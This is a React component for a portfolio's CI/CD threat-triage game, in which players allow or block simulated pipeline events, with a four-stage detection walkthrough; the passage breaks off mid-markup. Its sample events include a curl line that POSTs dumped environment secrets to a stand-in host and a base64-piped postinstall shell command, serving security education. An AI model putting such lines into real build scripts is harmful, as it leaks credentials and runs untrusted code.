import { useEffect, useState } from 'react';
import {
  CheckCircle2,
  AlertTriangle,
  ChevronLeft,
  ChevronRight,
  ArrowUpRight,
  ShieldCheck,
  ShieldAlert,
  RotateCcw,
  Eye,
} from 'lucide-react';
import { repoUrl } from '../data/portfolioData';
import { playBlip } from '../utils/synthAudio';
import { getDailySeedKey, seededShuffle } from '../utils/operatorState';

/**
 * Signature Interactive Moment:
 * GATEKEEPER // CI/CD Threat Triage Game + 4-Stage Pipeline Walkthrough
 *
 * Pure React + CSS (zero game engines or chart libraries, lazy-loaded chunk << 20 KB gzipped).
 * Connects directly to DEVOPS-Shield and Zetheta Algorithms anomaly-detection work.
 * All events and scores are explicitly labeled as illustrative simulation data.
 */

const HIGH_SCORE_KEY = 'as-gatekeeper-highscore';

const STAGES = [
  { id: 'ingest', num: '01', label: 'Ingest' },
  { id: 'extract', num: '02', label: 'Extract' },
  { id: 'score', num: '03', label: 'Score' },
  { id: 'alert', num: '04', label: 'Alert' },
];

const GAME_EVENTS = [
  {
    id: 'dependabot-patch',
    title: 'Dependency Patch PR',
    actor: 'dependabot[bot]',
    event: 'pull_request.synchronize',
    shouldBlock: false,
    rule: 'baseline_dependency_update',
    reason: 'Signed automation commit modifying only lockfile metadata with read-only permissions and zero egress.',
    payload: `branch: deps/vite-patch\nfiles:  package.json, package-lock.json\ncmd:    npm ci && npm test`,
    clues: [
      { key: 'signature', value: 'verified', suspect: false },
      { key: 'privilege_delta', value: '0 (read-only)', suspect: false },
      { key: 'outbound_host', value: 'none', suspect: false },
      { key: 'provenance', value: 'attached', suspect: false },
    ],
  },
  {
    id: 'unsigned-container',
    title: 'Release Container Push',
    actor: 'ci-runner-04',
    event: 'workflow_run.completed',
    shouldBlock: true,
    rule: 'unsigned_commit + missing_provenance',
    reason: 'A production tag was pushed without a commit signature or build attestation, while requesting packages:write.',
    payload: `target: registry/app:release-v1.4\nsigner: <missing>\nperms:  packages:write`,
    clues: [
      { key: 'signature', value: 'missing', suspect: true },
      { key: 'privilege_delta', value: '+1 (packages:write)', suspect: true },
      { key: 'outbound_host', value: 'none', suspect: false },
      { key: 'provenance', value: 'absent', suspect: true },
    ],
  },
  {
    id: 'docs-typo',
    title: 'README Typo Fix',
    actor: 'maintainer-rk',
    event: 'push (main)',
    shouldBlock: false,
    rule: 'docs_only_signed_commit',
    reason: 'Verified GPG-signed documentation edit touching only Markdown files. Zero workflow or runtime changes.',
    payload: `branch: main\nfiles:  README.md (+3 / -3)\nchecks: lint skipped (docs)`,
    clues: [
      { key: 'signature', value: 'verified', suspect: false },
      { key: 'privilege_delta', value: '0 (contents:read)', suspect: false },
      { key: 'outbound_host', value: 'none', suspect: false },
      { key: 'provenance', value: 'attached', suspect: false },
    ],
  },
  {
    id: 'env-exfil-step',
    title: 'Modified Build Script',
    actor: 'external-fork-pr',
    event: 'step.exec',
    shouldBlock: true,
    rule: 'env_read_with_egress',
    reason: 'Build step dumps environment variables and POSTs them to an unlisted external host.',
    payload: `workflow: .github/workflows/build.yml\ncmd: curl -sS -X POST https://unknown.example/c -d @env.tmp\nscope: secrets.*`,
    clues: [
      { key: 'signature', value: 'unverified', suspect: true },
      { key: 'privilege_delta', value: 'reads secrets.*', suspect: true },
      { key: 'outbound_host', value: 'unknown.example', suspect: true },
      { key: 'provenance', value: 'absent', suspect: true },
    ],
  },
  {
    id: 'night-test-suite',
    title: 'Nightly Regression Run',
    actor: 'github-actions[bot]',
    event: 'schedule.cron',
    shouldBlock: false,
    rule: 'scheduled_readonly_check',
    reason: 'Expected cron test run executing inside an isolated runner with pinned action SHAs and no write tokens.',
    payload: `cron:   0 2 * * *\naction: vitest --run\nperms:  contents:read`,
    clues: [
      { key: 'signature', value: 'pinned SHA', suspect: false },
      { key: 'privilege_delta', value: '0 (read-only)', suspect: false },
      { key: 'outbound_host', value: 'none', suspect: false },
      { key: 'provenance', value: 'attached', suspect: false },
    ],
  },
  {
    id: 'postinstall-curl',
    title: 'New npm postinstall Hook',
    actor: 'contrib-new-91',
    event: 'pull_request.opened',
    shouldBlock: true,
    rule: 'obfuscated_postinstall_exec',
    reason: 'Introduces a base64-encoded postinstall script that downloads and pipes a remote shell binary during npm install.',
    payload: `file:   package.json (scripts.postinstall)\ncmd:    echo "Y3VybC..." | base64 -d | sh\norigin: unverified mirror`,
    clues: [
      { key: 'signature', value: 'unverified', suspect: true },
      { key: 'privilege_delta', value: 'shell exec on install', suspect: true },
      { key: 'outbound_host', value: 'mirror-cdn.invalid', suspect: true },
      { key: 'provenance', value: 'absent', suspect: true },
    ],
  },
  {
    id: 'pinned-action-bump',
    title: 'Pinned Action SHA Bump',
    actor: 'renovate[bot]',
    event: 'pull_request.synchronize',
    shouldBlock: false,
    rule: 'verified_action_sha_pin',
    reason: 'Updates actions/checkout to a newer immutable commit SHA with valid signature and read-only workflow scope.',
    payload: `workflow: .github/workflows/deploy.yml\naction:   actions/checkout@v4 -> immutable SHA\nperms:    contents:read`,
    clues: [
      { key: 'signature', value: 'verified', suspect: false },
      { key: 'privilege_delta', value: '0 (contents:read)', suspect: false },
      { key: 'outbound_host', value: 'none', suspect: false },
      { key: 'provenance', value: 'attached', suspect: false },
    ],
  },
  {
    id: 'oidc-escalation',
    title: 'Workflow Token Scope Escalation',
    actor: 'unknown-ci-bot',
    event: 'push (ci-branch)',
    shouldBlock: true,
    rule: 'unexpected_write_all_permission',
    reason: 'Silently changes workflow permissions from contents:read to write-all with id-token write on an unreviewed branch.',
    payload: `file:   .github/workflows/release.yml\ndiff:   +permissions: write-all\nbranch: feat/hotfix-unsigned`,
    clues: [
      { key: 'signature', value: 'missing', suspect: true },
      { key: 'privilege_delta', value: '+write-all', suspect: true },
      { key: 'outbound_host', value: 'none', suspect: false },
      { key: 'provenance', value: 'absent', suspect: true },
    ],
  },
  {
    id: 'typosquat-pkg',
    title: 'Typosquatted Dependency Added',
    actor: 'pr-contributor-77',
    event: 'pull_request.opened',
    shouldBlock: true,
    rule: 'dependency_typosquat_alert',
    reason: 'Replaces "lodash" with look-alike package "lodahs-utils" published minutes ago with zero reputation.',
    payload: `file: package.json\ndiff: +"lodahs-utils": "^1.0.0"\nage:  14 minutes on registry`,
    clues: [
      { key: 'signature', value: 'unverified', suspect: true },
      { key: 'privilege_delta', value: 'new transitive dep', suspect: true },
      { key: 'outbound_host', value: 'npm-mirror.invalid', suspect: true },
      { key: 'provenance', value: 'absent', suspect: true },
    ],
  },
  {
    id: 'leaked-env-diff',
    title: 'Committed .env File in PR',
    actor: 'intern-branch-02',
    event: 'push (feature/auth)',
    shouldBlock: true,
    rule: 'secret_file_in_commit_diff',
    reason: 'Commit diff adds a plaintext .env file containing database credentials and API key entries.',
    payload: `file: .env (NEW FILE)\nkeys: DB_PASSWORD=<redacted>, API_KEY=<redacted>\nscan: 2 high-entropy hits`,
    clues: [
      { key: 'signature', value: 'verified', suspect: false },
      { key: 'privilege_delta', value: 'exposes credentials', suspect: true },
      { key: 'outbound_host', value: 'none', suspect: false },
      { key: 'provenance', value: 'secret_entropy_hit', suspect: true },
    ],
  },
  {
    id: 'docker-pin-digest',
    title: 'Docker Base Image Digest Pin',
    actor: 'platform-bot',
    event: 'pull_request.synchronize',
    shouldBlock: false,
    rule: 'immutable_image_digest_pin',
    reason: 'Replaces mutable tag with a verified SHA-256 container digest from the official registry.',
    payload: `file: Dockerfile\ndiff: FROM node:20-alpine@sha256:9f2c...`,
    clues: [
      { key: 'signature', value: 'verified', suspect: false },
      { key: 'privilege_delta', value: '0 (hardened)', suspect: false },
      { key: 'outbound_host', value: 'none', suspect: false },
      { key: 'provenance', value: 'attached', suspect: false },
    ],
  },
  {
    id: 'unit-test-pr',
    title: 'Vitest Unit Test Addition',
    actor: 'core-maintainer',
    event: 'pull_request.synchronize',
    shouldBlock: false,
    rule: 'signed_test_only_change',
    reason: 'Adds unit tests under src/tests/ with verified commit signature and zero dependency or workflow edits.',
    payload: `files: src/tests/operatorState.test.js (+42)\ncmd:   vitest --run`,
    clues: [
      { key: 'signature', value: 'verified', suspect: false },
      { key: 'privilege_delta', value: '0 (test scope)', suspect: false },
      { key: 'outbound_host', value: 'none', suspect: false },
      { key: 'provenance', value: 'attached', suspect: false },
    ],
  },
];

const WALKTHROUGH_SCENARIOS = [
  {
    id: 'benign-pr',
    label: 'Normal Dependency PR',
    badge: 'PASS',
    flagged: false,
    stages: {
      ingest: {
        summary: 'Signed commit arrives from a known automation branch touching only package lock metadata.',
        payload: `{
  "event": "pull_request.synchronize",
  "actor": "dependabot[bot]",
  "branch": "deps/vite-patch",
  "commit_signed": true,
  "files_changed": ["package.json", "package-lock.json"]
}`,
      },
      extract: {
        summary: 'Deterministic features show expected permissions, valid signature, and no outbound hosts.',
        metrics: [
          { key: 'commit_signature', value: 'verified', alert: false },
          { key: 'workflow_privilege_delta', value: '0 (read-only)', alert: false },
          { key: 'secret_entropy_hits', value: '0', alert: false },
          { key: 'new_outbound_hosts', value: '0', alert: false },
        ],
      },
      score: {
        summary: 'All heuristic checks remain well below the gate threshold.',
        scoreValue: 0.12,
        threshold: 0.7,
        breakdown: [
          { rule: 'unsigned_commit', weight: 0.0 },
          { rule: 'ci_permission_escalation', weight: 0.0 },
          { rule: 'suspicious_network_call', weight: 0.0 },
          { rule: 'dependency_diff_baseline', weight: 0.12 },
        ],
      },
      alert: {
        verdict: 'PIPELINE ALLOWED',
        action: 'Proceed to unit tests and artifact build.',
        detail: 'No anomaly rules fired. Event recorded in the audit log with hash chain reference.',
      },
    },
  },
  {
    id: 'unsigned-image',
    label: 'Unsigned Container Push',
    badge: 'FLAGGED',
    flagged: true,
    stages: {
      ingest: {
        summary: 'A release workflow pushes a container tag without a matching commit signature or provenance attestation.',
        payload: `{
  "event": "workflow_run.completed",
  "actor": "ci-runner-04",
  "target": "registry/app:release-v1.4",
  "commit_signed": false,
  "provenance_attached": false
}`,
      },
      extract: {
        summary: 'Two integrity checks fail immediately: missing signature and absent build attestation.',
        metrics: [
          { key: 'commit_signature', value: 'missing', alert: true },
          { key: 'provenance_attached', value: 'false', alert: true },
          { key: 'workflow_privilege_delta', value: '+1 (packages:write)', alert: true },
          { key: 'new_outbound_hosts', value: '0', alert: false },
        ],
      },
      score: {
        summary: 'Combined risk vector crosses the release gate threshold.',
        scoreValue: 0.78,
        threshold: 0.7,
        breakdown: [
          { rule: 'unsigned_commit', weight: 0.34 },
          { rule: 'missing_provenance', weight: 0.28 },
          { rule: 'ci_permission_escalation', weight: 0.16 },
          { rule: 'suspicious_network_call', weight: 0.0 },
        ],
      },
      alert: {
        verdict: 'RELEASE BLOCKED · FLAG #DS-204',
        action: 'Quarantine image tag and require maintainer review.',
        detail: 'Fired on unsigned_commit + missing_provenance. Deployment step halted before promotion.',
      },
    },
  },
];

function getRank(score) {
  if (score >= 800) return 'Principal Gatekeeper';
  if (score >= 550) return 'Security Lead';
  if (score >= 300) return 'Pipeline Reviewer';
  return 'Intern Analyst';
}

function readHighScore() {
  try {
    const raw = localStorage.getItem(HIGH_SCORE_KEY);
    const parsed = Number(raw);
    return Number.isFinite(parsed) && parsed > 0 ? parsed : 0;
  } catch {
    return 0;
  }
}

export default function PipelineInspector({ onComplete, onFxEvent, audioEnabled = false, embedded = false }) {
  const [mode, setMode] = useState('game');
  const [dailyMode, setDailyMode] = useState(false);
  const [blitzMode, setBlitzMode] = useState(false);
  const [timeLeft, setTimeLeft] = useState(60);
  const [shieldReady, setShieldReady] = useState(false);
  const [usedInspect, setUsedInspect] = useState(false);
  const dailyKey = getDailySeedKey();
  const activeEvents = dailyMode ? seededShuffle(GAME_EVENTS, dailyKey) : GAME_EVENTS;

  // Walkthrough state
  const [scenarioIdx, setScenarioIdx] = useState(1);
  const [stageIdx, setStageIdx] = useState(2);

  // Game state
  const [eventIdx, setEventIdx] = useState(0);
  const [score, setScore] = useState(0);
  const [streak, setStreak] = useState(0);
  const [bestStreak, setBestStreak] = useState(0);
  const [correctCount, setCorrectCount] = useState(0);
  const [lives, setLives] = useState(3);
  const [showClues, setShowClues] = useState(false);
  const [feedback, setFeedback] = useState(null);
  const [gameOver, setGameOver] = useState(false);
  const [highScore, setHighScore] = useState(readHighScore);

  const currentEvent = activeEvents[eventIdx];
  const scenario = WALKTHROUGH_SCENARIOS[scenarioIdx];
  const stage = STAGES[stageIdx];
  const stageData = scenario.stages[stage.id];

  const resetGame = (nextDaily = dailyMode, nextBlitz = blitzMode) => {
    setDailyMode(nextDaily);
    setBlitzMode(nextBlitz);
    setTimeLeft(60);
    setShieldReady(false);
    setEventIdx(0);
    setScore(0);
    setStreak(0);
    setBestStreak(0);
    setCorrectCount(0);
    setLives(3);
    setShowClues(false);
    setUsedInspect(false);
    setFeedback(null);
    setGameOver(false);
  };

  const commitHighScore = (finalScore) => {
    if (finalScore > highScore) {
      setHighScore(finalScore);
      try {
        localStorage.setItem(HIGH_SCORE_KEY, String(finalScore));
      } catch {
        // Ignore restricted storage errors
      }
    }
  };

  const decide = (blocked) => {
    if (feedback || gameOver || !currentEvent) return;

    if (onFxEvent) {
      onFxEvent({ type: blocked ? 'block' : 'allow', ts: Date.now() });
    }
    playBlip(blocked ? 'laser' : 'shield', audioEnabled);

    const correct = blocked === currentEvent.shouldBlock;
    if (correct) {
      const nextStreak = streak + 1;
      const multiplier = Math.min(3, 1 + Math.floor((nextStreak - 1) / 2));
      const bonus = showClues ? 100 : 140; // Reward reading payloads directly, never punish inspecting
      const points = bonus * multiplier;
      const nextScore = score + points;

      setScore(nextScore);
      setStreak(nextStreak);
      setBestStreak((prev) => Math.max(prev, nextStreak));
      setCorrectCount((prev) => prev + 1);
      if (nextStreak === 4) setShieldReady(true);
      commitHighScore(nextScore);
      playBlip('success', audioEnabled);

      setFeedback({
        correct: true,
        points,
        multiplier,
        headline: blocked ? 'Threat Blocked' : 'Safe Event Allowed',
        detail: currentEvent.reason,
        rule: currentEvent.rule,
      });
    } else if (shieldReady) {
      setShieldReady(false);
      setStreak(0);
      playBlip('shield', audioEnabled);
      setFeedback({
        correct: false,
        points: 0,
        multiplier: 1,
        headline: 'Streak Shield Absorbed Hit!',
        detail: currentEvent.reason,
        rule: currentEvent.rule,
      });
    } else {
      const nextLives = Math.max(0, lives - 1);
      setLives(nextLives);
      setStreak(0);
      playBlip('alert', audioEnabled);
      setFeedback({
        correct: false,
        points: 0,
        multiplier: 1,
        headline: blocked ? 'False Positive — Safe PR Blocked' : 'Breach — Threat Slipped Through',
        detail: currentEvent.reason,
        rule: currentEvent.rule,
      });
      if (nextLives === 0) {
        commitHighScore(score);
      }
    }
  };

  const nextRound = () => {
    if (lives === 0 || eventIdx + 1 >= activeEvents.length) {
      commitHighScore(score);
      if (onComplete) {
        onComplete(score, {
          zeroBreach: lives === 3 && correctCount === activeEvents.length,
          usedInspect,
          dailySeed: dailyMode,
          dailyKey: dailyMode ? dailyKey : undefined,
        });
      }
      setGameOver(true);
      setFeedback(null);
      return;
    }
    setEventIdx((prev) => prev + 1);
    setShowClues(false);
    setFeedback(null);
  };

  // Global keyboard controls when user is in Play Game mode (never steals form input)
  useEffect(() => {
    if (mode !== 'game' || !blitzMode || gameOver) return undefined;
    const id = setInterval(() => {
      setTimeLeft((prev) => {
        if (prev <= 1) {
          setGameOver(true);
          return 0;
        }
        return prev - 1;
      });
    }, 1000);
    return () => clearInterval(id);
  }, [mode, blitzMode, gameOver]);

  useEffect(() => {
    if (mode !== 'game') return;
    const onKeyDown = (e) => {
      const tag = e.target?.tagName;
      if (tag === 'INPUT' || tag === 'TEXTAREA' || tag === 'SELECT') return;
      const key = e.key.toLowerCase();

      if (gameOver && key === 'r') {
        e.preventDefault();
        resetGame();
        return;
      }
      if (feedback && (key === 'enter' || key === ' ')) {
        e.preventDefault();
        nextRound();
        return;
      }
      if (!feedback && !gameOver) {
        if (key === 'a') {
          e.preventDefault();
          decide(false);
        } else if (key === 'b') {
          e.preventDefault();
          decide(true);
        } else if (key === 'i') {
          e.preventDefault();
          setShowClues((v) => {
            if (!v) setUsedInspect(true);
            return !v;
          });
        }
      }
    };
    window.addEventListener('keydown', onKeyDown);
    return () => window.removeEventListener('keydown', onKeyDown);
  });

  const handleStageKeyDown = (e) => {
    if (e.key === 'ArrowRight') {
      e.preventDefault();
      setStageIdx((prev) => (prev + 1) % STAGES.length);
    } else if (e.key === 'ArrowLeft') {
      e.preventDefault();
      setStageIdx((prev) => (prev - 1 + STAGES.length) % STAGES.length);
    } else if (['1', '2', '3', '4'].includes(e.key)) {
      e.preventDefault();
      setStageIdx(Number(e.key) - 1);
    }
  };

  return (
    <section id="pipeline" className={embedded ? '' : 'section-rule py-16 sm:py-24'}>
      <div className={embedded ? '' : 'container-console'}>
        <div className="mb-6 flex flex-col gap-4 sm:flex-row sm:items-end sm:justify-between">
          <div>
            <p
              className="font-mono-telemetry mb-2 text-[11px] uppercase tracking-[0.08em]"
              style={{ color: 'var(--accent-signal)' }}
            >
              03 / Interactive Security Challenge
            </p>
            <h2
              className="text-[clamp(1.75rem,3.5vw,2.5rem)] font-bold leading-tight tracking-[-0.025em]"
              style={{ color: 'var(--text-primary)' }}
            >
              GATEKEEPER // CI/CD Threat Triage
            </h2>
          </div>

          <div className="flex flex-wrap items-center gap-2">
            <div
              className="inline-flex rounded-[4px] border p-0.5"
              style={{
                borderColor: 'var(--border-hairline)',
                backgroundColor: 'var(--bg-surface)',
              }}
              role="group"
              aria-label="Choose interactive mode"
            >
              <button
                type="button"
                onClick={() => setMode('game')}
                aria-pressed={mode === 'game'}
                className="font-mono-telemetry rounded-[3px] px-3 py-1.5 text-[11px] uppercase tracking-[0.05em]"
                style={{
                  backgroundColor: mode === 'game' ? 'var(--accent-signal-tint)' : 'transparent',
                  color: mode === 'game' ? 'var(--accent-signal)' : 'var(--text-secondary)',
                }}
              >
                Play Game
              </button>
              <button
                type="button"
                onClick={() => setMode('walkthrough')}
                aria-pressed={mode === 'walkthrough'}
                className="font-mono-telemetry rounded-[3px] px-3 py-1.5 text-[11px] uppercase tracking-[0.05em]"
                style={{
                  backgroundColor: mode === 'walkthrough' ? 'var(--accent-signal-tint)' : 'transparent',
                  color: mode === 'walkthrough' ? 'var(--accent-signal)' : 'var(--text-secondary)',
                }}
              >
                4-Stage Walkthrough
              </button>
            </div>

            <a
              href={repoUrl('DEVOPS-Shield')}
              target="_blank"
              rel="noopener noreferrer"
              className="font-mono-telemetry inline-flex items-center gap-1 text-xs underline-offset-4 hover:underline"
              style={{ color: 'var(--accent-signal)' }}
            >
              DEVOPS-Shield
              <ArrowUpRight size={13} aria-hidden="true" />
            </a>
          </div>
        </div>

        <p className="mb-6 max-w-[65ch] text-sm leading-relaxed" style={{ color: 'var(--text-secondary)' }}>
          {mode === 'game'
            ? 'You are the release gate. Triage 12 incoming CI/CD events before they hit production: Allow safe changes or Block supply-chain threats.'
            : 'Step a synthetic CI/CD event through the four conceptual stages of DEVOPS-Shield.'}{' '}
          <span style={{ color: 'var(--text-muted)' }}>
            Illustrative simulation — not live benchmark telemetry.
          </span>
        </p>

        <div
          className="overflow-hidden rounded-[8px] border"
          style={{
            borderColor: 'var(--border-hairline)',
            backgroundColor: 'var(--bg-surface)',
          }}
        >
          {mode === 'game' ? (
            <>
              {/* Telemetry HUD */}
              <div
                className="flex flex-wrap items-center justify-between gap-4 border-b px-5 py-3 font-mono-telemetry text-[11px]"
                style={{
                  borderColor: 'var(--border-hairline)',
                  backgroundColor: 'var(--bg-elevated)',
                }}
              >
                <div className="flex flex-wrap items-center gap-4">
                  <span style={{ color: 'var(--text-primary)' }}>
                    EVENT{' '}
                    <strong style={{ color: 'var(--accent-signal)' }}>
                      {gameOver ? activeEvents.length : eventIdx + 1}/{activeEvents.length}
                    </strong>
                  </span>
                  <button
                    type="button"
                    onClick={() => resetGame(!dailyMode, blitzMode)}
                    className="rounded-[3px] border px-2 py-0.5 text-[10px] uppercase tracking-[0.05em]"
                    style={{
                      borderColor: dailyMode ? 'var(--accent-signal)' : 'var(--border-hairline)',
                      color: dailyMode ? 'var(--accent-signal)' : 'var(--text-muted)',
                      backgroundColor: dailyMode ? 'var(--accent-signal-tint)' : 'transparent',
                    }}
                  >
                    {dailyMode ? `Daily ${dailyKey}` : 'Daily Seed'}
                  </button>
                  <button
                    type="button"
                    onClick={() => resetGame(dailyMode, !blitzMode)}
                    className="rounded-[3px] border px-2 py-0.5 text-[10px] uppercase tracking-[0.05em]"
                    style={{
                      borderColor: blitzMode ? 'var(--accent-alert)' : 'var(--border-hairline)',
                      color: blitzMode ? 'var(--accent-alert)' : 'var(--text-muted)',
                      backgroundColor: blitzMode ? 'var(--accent-alert-tint)' : 'transparent',
                    }}
                  >
                    {blitzMode ? `Blitz ${timeLeft}s` : '60s Blitz'}
                  </button>
                  {shieldReady && (
                    <span
                      className="rounded-[3px] border px-2 py-0.5 text-[10px] uppercase"
                      style={{
                        borderColor: 'var(--accent-signal)',
                        color: 'var(--accent-signal)',
                        backgroundColor: 'var(--accent-signal-tint)',
                      }}
                    >
                      SHIELD READY
                    </span>
                  )}
                  <span style={{ color: 'var(--text-secondary)' }}>
                    SCORE <strong style={{ color: 'var(--text-primary)' }}>{score}</strong>
                  </span>
                  <span style={{ color: 'var(--text-secondary)' }}>
                    STREAK{' '}
                    <strong style={{ color: streak >= 2 ? 'var(--accent-signal)' : 'var(--text-primary)' }}>
                      {streak}x
                    </strong>
                  </span>
                  {highScore > 0 && (
                    <span style={{ color: 'var(--text-muted)' }}>BEST {highScore}</span>
                  )}
                </div>

                <div className="flex items-center gap-2" aria-label={`Integrity remaining: ${lives} of 3`}>
                  <span style={{ color: 'var(--text-muted)' }}>INTEGRITY</span>
                  <span className="inline-flex gap-1">
                    {[0, 1, 2].map((idx) => (
                      <span
                        key={idx}
                        className="h-2.5 w-4 rounded-[2px] border"
                        style={{
                          borderColor: idx < lives ? 'var(--accent-signal)' : 'var(--border-strong)',
                          backgroundColor: idx < lives ? 'var(--accent-signal)' : 'transparent',
                        }}
                        aria-hidden="true"
                      />
                    ))}
                  </span>
                </div>
              </div>

              {gameOver ? (
                <div className="p-6 sm:p-8 text-center">
                  <p
                    className="font-mono-telemetry mb-2 text-[11px] uppercase tracking-[0.08em]"
                    style={{ color: lives > 0 ? 'var(--accent-signal)' : 'var(--accent-alert)' }}
                  >
                    {lives > 0 ? 'Shift Complete' : 'Pipeline Compromised'}
                  </p>
                  <h3 className="mb-2 text-2xl font-bold" style={{ color: 'var(--text-primary)' }}>
                    Rank: {getRank(score)}
                  </h3>
                  <p className="mb-6 text-sm" style={{ color: 'var(--text-secondary)' }}>
                    You triaged <strong style={{ color: 'var(--text-primary)' }}>{correctCount}/{activeEvents.length}</strong> events
                    correctly with a best streak of <strong style={{ color: 'var(--text-primary)' }}>{bestStreak}</strong>.
                  </p>

                  <div className="mb-8 inline-grid grid-cols-3 gap-px overflow-hidden rounded-[6px] border font-mono-telemetry text-xs" style={{ borderColor: 'var(--border-hairline)', backgroundColor: 'var(--border-hairline)' }}>
                    <div className="px-5 py-3" style={{ backgroundColor: 'var(--bg-canvas)' }}>
                      <div className="text-[10px]" style={{ color: 'var(--text-muted)' }}>SCORE</div>
                      <div className="mt-0.5 text-base font-medium" style={{ color: 'var(--accent-signal)' }}>{score}</div>
                    </div>
                    <div className="px-5 py-3" style={{ backgroundColor: 'var(--bg-canvas)' }}>
                      <div className="text-[10px]" style={{ color: 'var(--text-muted)' }}>HIGH</div>
                      <div className="mt-0.5 text-base font-medium" style={{ color: 'var(--text-primary)' }}>{highScore}</div>
                    </div>
                    <div className="px-5 py-3" style={{ backgroundColor: 'var(--bg-canvas)' }}>
                      <div className="text-[10px]" style={{ color: 'var(--text-muted)' }}>ACCURACY</div>
                      <div className="mt-0.5 text-base font-medium" style={{ color: 'var(--text-primary)' }}>
                        {Math.round((correctCount / activeEvents.length) * 100)}%
                      </div>
                    </div>
                  </div>

                  <div>
                    <button
                      type="button"
                      onClick={resetGame}
                      className="font-mono-telemetry inline-flex items-center gap-2 rounded-[4px] px-4 py-2.5 text-xs font-medium uppercase tracking-[0.06em]"
                      style={{
                        backgroundColor: 'var(--accent-signal)',
                        color: 'var(--bg-canvas)',
                      }}
                    >
                      <RotateCcw size={14} aria-hidden="true" />
                      Play Again [R]
                    </button>
                  </div>
                </div>
              ) : (
                <div className={`p-5 sm:p-6 space-y-5 ${showClues ? 'braindance-overlay' : ''}`}>
                  {/* Event Header */}
                  <div className="flex flex-wrap items-start justify-between gap-3">
                    <div>
                      <div className="font-mono-telemetry mb-1 flex flex-wrap items-center gap-2 text-[11px]" style={{ color: 'var(--text-muted)' }}>
                        <span>{currentEvent.event}</span>
                        <span>·</span>
                        <span>actor: {currentEvent.actor}</span>
                      </div>
                      <h3 className="text-lg sm:text-xl font-bold" style={{ color: 'var(--text-primary)' }}>
                        {currentEvent.title}
                      </h3>
                    </div>

                    <button
                      type="button"
                      onClick={() => {
                        setShowClues((v) => {
                          if (!v) setUsedInspect(true);
                          return !v;
                        });
                      }}
                      aria-expanded={showClues}
                      className="font-mono-telemetry inline-flex items-center gap-1.5 rounded-[4px] border px-3 py-1.5 text-[11px] uppercase tracking-[0.05em]"
                      style={{
                        borderColor: showClues ? 'var(--accent-signal)' : 'var(--border-strong)',
                        backgroundColor: showClues ? 'var(--accent-signal-tint)' : 'var(--bg-canvas)',
                        color: showClues ? 'var(--accent-signal)' : 'var(--text-primary)',
                      }}
                    >
                      <Eye size={13} aria-hidden="true" />
                      {showClues ? 'Hide Features [I]' : 'Inspect Features [I]'}
                    </button>
                  </div>

                  {/* Payload */}
                  <pre
                    className="font-mono-telemetry overflow-x-auto rounded-[6px] border p-4 text-xs leading-relaxed"
                    style={{
                      borderColor: 'var(--border-hairline)',
                      backgroundColor: 'var(--bg-canvas)',
                      color: 'var(--text-primary)',
                    }}
                  >
                    <code>{currentEvent.payload}</code>
                  </pre>

                  {/* Optional Extracted Feature Signals */}
                  {showClues && (
                    <dl className="grid gap-2.5 sm:grid-cols-2">
                      {currentEvent.clues.map((c) => (
                        <div
                          key={c.key}
                          className="flex items-center justify-between rounded-[4px] border px-3.5 py-2.5 font-mono-telemetry text-[11px]"
                          style={{
                            borderColor: c.suspect ? 'var(--accent-alert)' : 'var(--border-hairline)',
                            backgroundColor: c.suspect ? 'var(--accent-alert-tint)' : 'var(--bg-canvas)',
                          }}
                        >
                          <dt style={{ color: 'var(--text-secondary)' }}>{c.key}</dt>
                          <dd
                            className="font-medium"
                            style={{ color: c.suspect ? 'var(--accent-alert)' : 'var(--accent-signal)' }}
                          >
                            {c.value}
                          </dd>
                        </div>
                      ))}
                    </dl>
                  )}

                  {/* Feedback or Action Buttons */}
                  {feedback ? (
                    <div
                      role="status"
                      aria-live="polite"
                      className="rounded-[6px] border p-4 sm:p-5"
                      style={{
                        borderColor: feedback.correct ? 'var(--accent-signal)' : 'var(--accent-alert)',
                        backgroundColor: feedback.correct ? 'var(--accent-signal-tint)' : 'var(--accent-alert-tint)',
                      }}
                    >
                      <div className="mb-1.5 flex flex-wrap items-center justify-between gap-2 font-mono-telemetry text-xs font-medium">
                        <span
                          className={`inline-flex items-center gap-1.5 uppercase tracking-[0.06em] ${!feedback.correct ? 'anomaly-glitch' : ''}`}
                          style={{ color: feedback.correct ? 'var(--accent-signal)' : 'var(--accent-alert)' }}
                        >
                          {feedback.correct ? <CheckCircle2 size={15} aria-hidden="true" /> : <AlertTriangle size={15} aria-hidden="true" />}
                          {feedback.headline}
                        </span>
                        {feedback.correct && (
                          <span className="relative inline-flex items-center" style={{ color: 'var(--accent-signal)' }}>
                            +{feedback.points} pts {feedback.multiplier > 1 ? `(${feedback.multiplier}x)` : ''}
                            <span
                              key={`${eventIdx}-${feedback.points}`}
                              className="xp-float-badge absolute -top-5 right-0 text-[10px] font-semibold whitespace-nowrap"
                              aria-hidden="true"
                            >
                              +{feedback.points} XP
                            </span>
                          </span>
                        )}
                      </div>
                      <p className="mb-1 text-sm" style={{ color: 'var(--text-primary)' }}>
                        {feedback.detail}
                      </p>
                      <p className="font-mono-telemetry mb-4 text-[11px]" style={{ color: 'var(--text-muted)' }}>
                        Rule: {feedback.rule}
                      </p>
                      <button
                        type="button"
                        onClick={nextRound}
                        className="font-mono-telemetry inline-flex items-center gap-1.5 rounded-[4px] px-4 py-2 text-xs font-medium uppercase tracking-[0.06em]"
                        style={{
                          backgroundColor: 'var(--text-primary)',
                          color: 'var(--bg-canvas)',
                        }}
                      >
                        {lives === 0 || eventIdx + 1 >= activeEvents.length ? 'View Summary' : 'Next Event [Enter]'}
                        <ChevronRight size={14} aria-hidden="true" />
                      </button>
                    </div>
                  ) : (
                    <div className="grid gap-3 sm:grid-cols-2">
                      <button
                        type="button"
                        onClick={() => decide(false)}
                        className="font-mono-telemetry flex items-center justify-center gap-2 rounded-[4px] border px-4 py-3 text-xs font-medium uppercase tracking-[0.06em] transition-colors hover:opacity-90"
                        style={{
                          borderColor: 'var(--accent-signal)',
                          backgroundColor: 'var(--accent-signal-tint)',
                          color: 'var(--accent-signal)',
                        }}
                      >
                        <ShieldCheck size={16} aria-hidden="true" />
                        Allow Release [A]
                      </button>

                      <button
                        type="button"
                        onClick={() => decide(true)}
                        className="font-mono-telemetry flex items-center justify-center gap-2 rounded-[4px] border px-4 py-3 text-xs font-medium uppercase tracking-[0.06em] transition-colors hover:opacity-90"
                        style={{
                          borderColor: 'var(--accent-alert)',
                          backgroundColor: 'var(--accent-alert-tint)',
                          color: 'var(--accent-alert)',
                        }}
                      >
                        <ShieldAlert size={16} aria-hidden="true" />
                        Block Threat [B]
                      </button>
                    </div>
                  )}

                  <p className="font-mono-telemetry text-[10px]" style={{ color: 'var(--text-muted)' }}>
